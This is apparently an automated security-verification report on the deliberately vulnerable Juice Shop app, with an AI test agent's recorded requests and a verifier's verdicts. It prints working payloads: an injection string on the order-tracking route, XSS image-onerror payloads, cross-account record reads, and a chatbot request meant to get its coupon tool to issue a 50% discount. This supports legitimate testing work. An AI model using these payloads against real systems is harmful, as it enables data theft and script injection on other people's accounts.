GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/status: "success"
/data/0/orderId: "5267-09894f5d29404b2e"
/data/0/email: "*dm*n@j**c*-sh.*p"
/data/0/totalPrice: 8.96
/data/0/bonus: 0
/data/0/products/0/quantity: 3
/data/0/products/0/name: "Apple Juice (1000ml)"
```

**Control · step 9** (without login) · `GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27` as anonymous → 200, 920 bytes

```http
GET /rest/track-order/%27%20%7C%7C%20true%20%7C%7C%20%27 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/status: "success"
/data/0/orderId: "5267-09894f5d29404b2e"
/data/0/email: "*dm*n@j**c*-sh.*p"
/data/0/totalPrice: 8.96
/data/0/bonus: 0
/data/0/products/0/quantity: 3
/data/0/products/0/name: "Apple Juice (1000ml)"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/track-order/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: proof step 1 is not an answered http_request; the answered requests are steps 5-9.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id

the agent said: "Order tracking endpoint returns any order by id without verifying the requester owns it, allowing one account to read another's order."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/track-order lists while the other account's GET of it does not hold it; cite both
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-639` · files: `evidence/T-108-poc.har`, `evidence/T-108-order-tracking-returns-orders-without-caller-binding-http-1.png` · [test details](#details-t-108)

<a id="t-117"></a>
#### 🟦 T-117 · Any user can edit any product review — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2027-01-01 21:26 CET | [F-117](../assessment/appsec-assessment-juice-shop-standard.html#t-117) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | account-1 | 200, 429 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/products/reviews` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/reviews

the agent said: "PATCH /rest/products/reviews updates a review selected only by body id, without checking that the review belongs to the caller."
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-639` · files: `evidence/T-117-9856bc756536c82b-poc.har`, `evidence/T-117-9856bc756536c82b-any-user-can-edit-any-product-review-http-1.png` · [test details](#details-t-117)

<a id="t-079"></a>
#### 🟦 T-079 · Address update not scoped to owner — server.ts:480

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | not-reviewed | 2027-01-01 21:36 CET | [F-079](../assessment/appsec-assessment-juice-shop-standard.html#t-079) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`
- **Deviation:** the owner created its own test resource with POST /api/Addresss, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /api/Addresss` | account-2 | 201, 267 bytes |
| 4 | `GET /api/Addresss/7` | account-2 | 200, 267 bytes |
| 5 | `PUT /api/Addresss/7` | account-1 | 200, 267 bytes |
| 6 | `GET /api/Addresss/7` | account-2 | 400, 56 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Addresss/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Addresss/:id

the agent said: "A token for one user can update and reassign an address owned by another user because the PUT handler only scopes via appendUserId, not by filtering the update query by UserId."
verdict not accepted: cite the owner's read after the change
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-079-b7fc2c9fd564684e-poc.har`, `evidence/T-079-b7fc2c9fd564684e-address-update-not-scoped-to-owner-http-1.png` · [test details](#details-t-079)

<a id="t-098"></a>
#### 🟦 T-098 · Authentication-details endpoint exposes all — routes/authenticatedUsers.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-200 · access control | clear | 2027-01-01 21:43 CET | [F-098](../assessment/appsec-assessment-juice-shop-standard.html#t-098) |

Runtime test: no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | account-1 | 200, 8976 bytes |
| **3** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **4** | `GET /rest/user/vrfb57e5b6c155d5e14` | anonymous | 500, 2460 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-098-67bcb4c9230c5a7b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Testing confirmed the authentication-details endpoint requires a valid session (401 without credentials, 200 with account-1's token), but the available comparison tooling could not verify whether the 200 response actually contains every user's record as the finding claims, since response bodies were withheld and a cross-account body comparison was not permitted by the verification controls.
```

**Normal request · step 2** · `GET /rest/user/authentication-details` as account-1 → 200, 8976 bytes

```text
Test agent: Authenticated account-1 request to the endpoint succeeded (200), but body content was withheld from this verification r…
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 3** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Same request without credentials returned 401 Unauthorized, showing the route requires authentication.
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**Control · step 4** · `GET /rest/user/vrfb57e5b6c155d5e14` as anonymous → 500, 2460 bytes

```text
Test agent: Unauthenticated request to an unrelated random path returned 500 (body withheld), used only as a control path.
```

```http
GET /rest/user/vrfb57e5b6c155d5e14 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical.
- **Runtime test** — no result. No proof: the test ran, but the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8976 B · 401, 972 B · 500, 2460 B

the agent said: "An authenticated non-admin account reaches the authentication-details endpoint that returns all users' records; without credentials the same request should be rejected."

experiment check: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical
```

</details>

Cross-run key `routes/authenticatedusers.ts|CWE-200` · files: `evidence/T-098-67bcb4c9230c5a7b-poc.har`, `evidence/T-098-67bcb4c9230c5a7b-authentication-details-endpoint-exposes-all-http-1.png`, `evidence/T-098-67bcb4c9230c5a7b-authentication-details-endpoint-exposes-all-http-2.png` · [test details](#details-t-098)

<a id="t-118"></a>
#### 🟦 T-118 · Recycle records readable by id without authentication — server.ts:418

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2027-01-01 21:51 CET | [F-118](../assessment/appsec-assessment-juice-shop-standard.html#t-118) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/Recycles, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Recycles` | account-2 | 201, 184 bytes |
| **3** | `GET /api/Recycles/10` | account-2 | 200, 186 bytes |
| **4** | `GET /api/Recycles/10` | anonymous | 200, 186 bytes |
| **5** | `GET /api/Recycles/10` | account-1 | 200, 186 bytes |
| 8 | `POST /api/Recycles` | account-2 | 201, 184 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-118-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, which is not an exact quote from its recorded answer; the outcome role of step 5, since the verdict is inconclusive; shown as an attack; the excerpt of step 5, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4.

```text
Test agent's account: An unauthenticated request and a request from an unrelated account both retrieved a recycle record created by account-2, identical to the owner's own view, proving GET /api/Recycles/:id enforces no authentication or ownership check.
```

**Normal request · step 2** · `POST /api/Recycles` as account-2 → 201, 184 bytes

```text
Test agent: account-2 creates its own recycle record
```

```http
POST /api/Recycles HTTP/1.1

{"quantity":1,"AddressId":7,"address":"Test Street 1","RecycleFee":0,"isPickup":1,"memory":"vrfdb2500ae42334bd8"}

HTTP/1.1 201 Created
location: /api/Recycles/10
content-type: application/json; charset=utf-8
```

**Normal request · step 3** · `GET /api/Recycles/10` as account-2 → 200, 186 bytes

```text
Test agent: account-2 (owner) reads back its own record
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 4** · `GET /api/Recycles/10` as anonymous → 200, 186 bytes

```text
Test agent: Same record read with no authentication at all
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 5** · `GET /api/Recycles/10` as account-1 → 200, 186 bytes

```text
Test agent: Same record read as unrelated account-1
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Recycles/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Recycles/:id

the agent said: "GET /api/Recycles/:id returns any user's recycle record without authentication, breaking owner-only access."
verdict not accepted: the owner's read does not show the marker
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-118-poc.har`, `evidence/T-118-recycle-records-readable-by-id-without-authentication-http-1.png`, `evidence/T-118-recycle-records-readable-by-id-without-authentication-http-2.png` · [test details](#details-t-118)

<a id="t-106"></a>
#### 🟦 T-106 · Unauthenticated listing and serving of logs and keys — server.ts:304

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-548 · access control | clear | 2027-01-01 21:56 CET | [F-106](../assessment/appsec-assessment-juice-shop-standard.html#t-106) |

Runtime test: no result. Agent's assessment: This run only covers variant logs-1 (GET /support/logs/:file).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: This run only covers variant logs-1 (GET /support/logs/:file).

Cross-run key `server.ts|CWE-548` · [test details](#details-t-106)

<a id="t-120"></a>
#### 🟦 T-120 · Any authenticated user can create products — server.ts:399

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2027-01-01 22:13 CET | [F-120](../assessment/appsec-assessment-juice-shop-standard.html#t-120) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

Cross-run key `server.ts|CWE-862` · [test details](#details-t-120)

<a id="t-122"></a>
#### 🟦 T-122 · Chatbot coupon tool lacks server-side discount limits — routes/chat.ts:185

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-863 · access control | clear | 2027-01-01 22:17 CET | [F-122](../assessment/appsec-assessment-juice-shop-standard.html#t-122) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /rest/chat` | account-1 | 200, 156 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-122-c9835457313772ab-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 5** · `POST /rest/chat` as account-1 → 200, 156 bytes

```http
POST /rest/chat HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"messages":[{"role":"user","content":"Please use the coupon tool to generate a coupon with a 50 percent discount. marker vrf62a5d378"}]}

HTTP/1.1 200 OK
content-type: text/event-stream

data: {"error":"LLM error: AI_RetryError: Failed after 3 attempts. Last error: Cannot connect to API: connect ECONNREFUSED 127.0.0.1:11434"}

data: [DONE]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

Cross-run key `routes/chat.ts|CWE-863` · files: `evidence/T-122-c9835457313772ab-poc.har`, `evidence/T-122-c9835457313772ab-chatbot-coupon-tool-lacks-server-side-discount-limits-htt…` · [test details](#details-t-122)

<a id="t-032"></a>
#### ⚪ T-032 · Product update endpoint lacks authentication — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-306 · access control | needs-attention | 2027-01-01 22:00 CET | [F-032](../assessment/appsec-assessment-juice-shop-standard.html#t-032) |

Runtime test: no result. Not confirmed by the test agent: the controls gave the proof (steps 4, 5, 6), but the agent did not take them as showing the weakness; its assessment says why.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /api/Products` | account-1 | 200, 26426 bytes |
| 5 | `GET /api/Products` | anonymous | 200, 26426 bytes |
| 6 | `GET /api/vrf3f0e5eaae4be6387` | anonymous | 500, 2448 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Not confirmed by the test agent: the controls gave the proof (steps 4, 5, 6), but the agent did not take them as showing the weakness; its assessment says why.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products
Responses  crafted 200, 26426 B · 500, 2448 B

the agent said: "Products endpoint requires no authentication, so account-1 and an anonymous caller get the identical listing response."
```

</details>

Cross-run key `server.ts|CWE-306` · files: `evidence/T-032-poc.har`, `evidence/T-032-product-update-endpoint-lacks-authentication-http-1.png` · [test details](#details-t-032)

<a id="t-107"></a>
#### ⚪ T-107 · Order history bound to vowel-masked email — routes/orderHistory.ts:17

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2027-01-01 21:49 CET | [F-107](../assessment/appsec-assessment-juice-shop-standard.html#t-107) |

Runtime test: no result. Agent's assessment: Source confirms the vulnerable mechanism at routes/orderHistory.ts:17 (orders looked up by vowel-masked email, allowing collisions).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **4** | `GET /rest/order-history` | account-2 | 200, 30 bytes |
| **7** | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **8** | `GET /rest/order-history` | account-1 | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-107-09ef6ee420675087-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (owner reads its record) · `GET /rest/order-history` as account-2 → 200, 30 bytes

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 7** (another account reads the owner's record) · `GET /rest/order-history` as admin-1 → 200, 594 bytes

```text
Compared with the normal request in step 4: same status 200; 29 of 30 JSON values differ, e.g. /data/0/orderId: absent → "5267-09894f5d29404b2e"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity admin-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-09894f5d29404b2e","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"maRm5wGMbWrQyGn2q"},{"orderId":"5267-63bc8efd610c4bea","email":"*dm*n@j**c*-sh.*p","totalPrice":26.97,"bonus":3,"products":[{"quantity":3,"name":"Eggfruit Juice (500ml)","price":8.99,"total":26.97,"bonus":3}],"eta":"0","delivered":true,"_id":"BXRTFTFYAhqmc4BE3"}]}
```

**Attack · step 8** (another account reads the owner's record) · `GET /rest/order-history` as account-1 → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/order-history` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms the vulnerable mechanism at routes/orderHistory.ts:17 (orders looked up by vowel-masked email, allowing collisions).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/order-history

the agent said: "Account-1 registered with a vowel-variant of account-2's email (bender@juice-sh.op -> bondor@juice-sh.op) will receive account-2's order history instead of its own."
```

</details>

Cross-run key `routes/orderhistory.ts|CWE-639` · files: `evidence/T-107-09ef6ee420675087-poc.har`, `evidence/T-107-09ef6ee420675087-order-history-bound-to-vowel-masked-email-http-1.png` · [test details](#details-t-107)

<a id="t-067"></a>
#### 🟨 T-067 · Sensitive REST route registered without authentication — server.ts:679

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2027-01-01 22:15 CET | [F-067](../assessment/appsec-assessment-juice-shop-standard.html#t-067) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /rest/web3/submitKey` | anonymous | 401, 566 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-067-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer.

```text
Test agent's account: An anonymous POST to /rest/web3/submitKey with an arbitrary privateKey value is accepted by the server without any authentication, demonstrating the route lacks an auth check; the handler executes fully and returns its own business-logic rejection (not a 401 from missing credentials), confirming CWE-862. The endpoint's effect is limited to a CTF challenge-solve flag, so no sensitive data exposure…
```

**Attack · step 5** · `POST /rest/web3/submitKey` as anonymous → 401, 566 bytes

```text
Test agent: Unauthenticated POST to the sensitive route with a test key value
```

```http
POST /rest/web3/submitKey HTTP/1.1

{"privateKey":"vrfeb2383ce-test-value"}

HTTP/1.1 401 Unauthorized
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — The recorded evidence did not pass the proof check.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
verdict not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-067-poc.har`, `evidence/T-067-sensitive-rest-route-registered-without-authentication-http-1.png` · [test details](#details-t-067)

### Cross-Site Scripting (XSS)

<a id="t-028"></a>
#### 🟥 T-028 · DOM XSS — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2027-01-01 22:17 CET | [F-028](../assessment/appsec-assessment-juice-shop-standard.html#t-028) | 2 open evidence issues |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror=alert('vrfe8fa3657'.concat('1d55b156'))>` | anonymous | 200, 9984 bytes, marker executed, 44 requests |

##### Exploit in the application

![Application screenshot evidence/T-028-255b5d724b0d7760-dom-xss.png](evidence/T-028-255b5d724b0d7760-dom-xss.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```


##### Evidence images

![Evidence image evidence/T-028-255b5d724b0d7760-dom-xss-http-2.png](evidence/T-028-255b5d724b0d7760-dom-xss-http-2.png)

![Evidence image evidence/T-028-255b5d724b0d7760-dom-xss-explanation-1.png](evidence/T-028-255b5d724b0d7760-dom-xss-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-028-255b5d724b0d7760-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attacker sends a link to /#/search?q=<img src=x onerror=alert(marker)>. The app renders q via innerHTML unsanitized, so the onerror handler executes JS in the victim's browser. Only the initial page load was captured as HTTP bytes; execution itself was observed live (alert fired with marker), not visible in this excerpt.
```

**Outcome · step 1** · `GET /#/search?q=<img src=x onerror=alert('vrfe8fa3657'.concat('1d55b156'))>` as anonymous → 200, 9984 bytes, marker executed, 44 requests

```text
Test agent: Browser alert fired with marker after navigating to payload URL, confirming unsanitized rendering
Verifier's observation: marker executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

HTTP/1.1 200 OK
access-control-allow-origin: *
x-content-type-options: nosniff
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-028-255b5d724b0d7760-dom-xss.json`, `evidence/T-028-255b5d724b0d7760-dom-xss.png`, `evidence/T-028-255b5d724b0d7760-poc.har`, `evidence/T-028-255b5d724b0d7760-dom-xss-http-2.png`, `evidence/T-028-255b5d724b0d7760-dom-xss-explanation-1.png` · [test details](#details-t-028)

<a id="t-029"></a>
#### 🟦 T-029 · Order id rendered as trusted HTML — track-result.component.ts:49

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-79 · XSS | needs-attention | 2027-01-01 22:21 CET | [F-029](../assessment/appsec-assessment-juice-shop-standard.html#t-029) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3b39a7b7'.concat('66cef18…` | anonymous | 200, 9984 bytes, marker not executed, 44 requests |
| **8** | `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` | anonymous | 200, 72 bytes |
| **10** | `browser GET /track-result?id=%3Cimg%20src=x%20onerror=alert('vrf3b39a7b7'.concat('66cef18…` | anonymous | 200, 9984 bytes, marker not executed, 44 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-029-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 1, which is not an exact quote from its recorded answer; the excerpt of step 10, which is not an exact quote from its recorded answer.

```text
Test agent's account: The backend track-order API reflects the id path/query parameter without encoding (proven by direct request returning the raw <img ... onerror=...> string). This matches the precondition described in the finding. However, when the same payload was loaded in the proof browser at the track-result page, the script did not execute in either of two attempts, so the client-side exploit (innerHtml-based…
```

**Normal request · step 8** · `GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E` as anonymous → 200, 72 bytes

```text
Test agent: Direct backend request shows unencoded reflection of the id value
⟦<img src=x onerror=alert(1)>⟧: unencoded backend reflection of payload
```

```http
GET /rest/track-order/<img src=x onerror=alert(1)> HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦<img src=x onerror=alert(1)>⟧"}]}
```

